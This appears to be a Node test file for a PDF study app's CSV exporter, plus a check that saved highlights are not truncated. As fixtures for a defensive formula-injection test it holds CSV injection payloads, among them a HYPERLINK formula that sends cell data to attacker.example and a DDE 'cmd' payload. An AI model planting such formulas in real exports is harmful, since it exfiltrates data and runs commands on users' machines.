// Audit 2026-12-28: study export from untrusted PDF text (AP-04) and silent highlight truncation (AP-10).
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { buildStudyCsv } from "../src/lib/studyExporter";
import { SELECTION_MAX_CHARS } from "../src/lib/touchUi";
import type { OutlineItem, StoredPdfMeta } from "../src/types";
import { page } from "./helpers";

function meta(highlightText: string, note = ""): StoredPdfMeta {
  return {
    id: "x",
    fileName: "evil.pdf",
    fileSize: 1,
    pageCount: 2,
    lastPage: 1,
    zoom: 1,
    pinnedPages: [2],
    openedAt: 0,
    highlights: [{ id: "h", page: 1, text: highlightText, color: "yellow", note, createdAt: 0 }],
    notes: [],
  } as unknown as StoredPdfMeta;
}

const opts = { includePinned: true, includeHighlights: true, includeNotes: true, includePageExcerpts: true };

/** Cells of every data row, parsed with RFC 4180 quoting. */
function cells(csv: string): string[] {
  const out: string[] = [];
  const body = csv.replace(/^\uFEFF/, "");
  let cur = "";
  let q = false;
  for (let i = 0; i < body.length; i++) {
    const c = body[i];
    if (q) {
      if (c === '"' && body[i + 1] === '"') { cur += '"'; i++; }
      else if (c === '"') q = false;
      else cur += c;
    } else if (c === '"') q = true;
    else if (c === "," || c === "\n") { out.push(cur.replace(/\r$/, "")); cur = ""; }
    else cur += c;
  }
  out.push(cur);
  return out;
}

test("AP-04: CSV cells taken from the PDF or a note cannot start a spreadsheet formula", () => {
  const payloads = ['=HYPERLINK("https://attacker.example/?d="&A1,"click")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(1,2)", "\t=1+1"];
  const outline: OutlineItem[] = [{ title: "=1+1 section from PDF outline", page: 1 } as OutlineItem];
  for (const p of payloads) {
    const csv = buildStudyCsv(meta(p, p), outline, [page(1, "x"), page(2, `${p} page text`)], [], opts);
    for (const cell of cells(csv)) {
      assert.doesNotMatch(cell, /^[=+\-@\t\r]/, `formula-leading cell in CSV export: ${JSON.stringify(cell)}`);
    }
  }
});

test("AP-10: a highlight the selection bar accepts is saved whole (App.tsx cap == SELECTION_MAX_CHARS)", () => {
  const app = readFileSync(new URL("../src/App.tsx", import.meta.url), "utf8");
  const start = app.indexOf("const handleAddHighlight");
  assert.ok(start > 0);
  const body = app.slice(start, start + 600);
  const m = body.match(/\.slice\(0,\s*(\d+)\)/);
  // Either no numeric cap, or the same cap the selection bar uses.
  if (m) assert.equal(Number(m[1]), SELECTION_MAX_CHARS, `highlights are cut at ${m[1]} chars but selections up to ${SELECTION_MAX_CHARS} are accepted`);
});
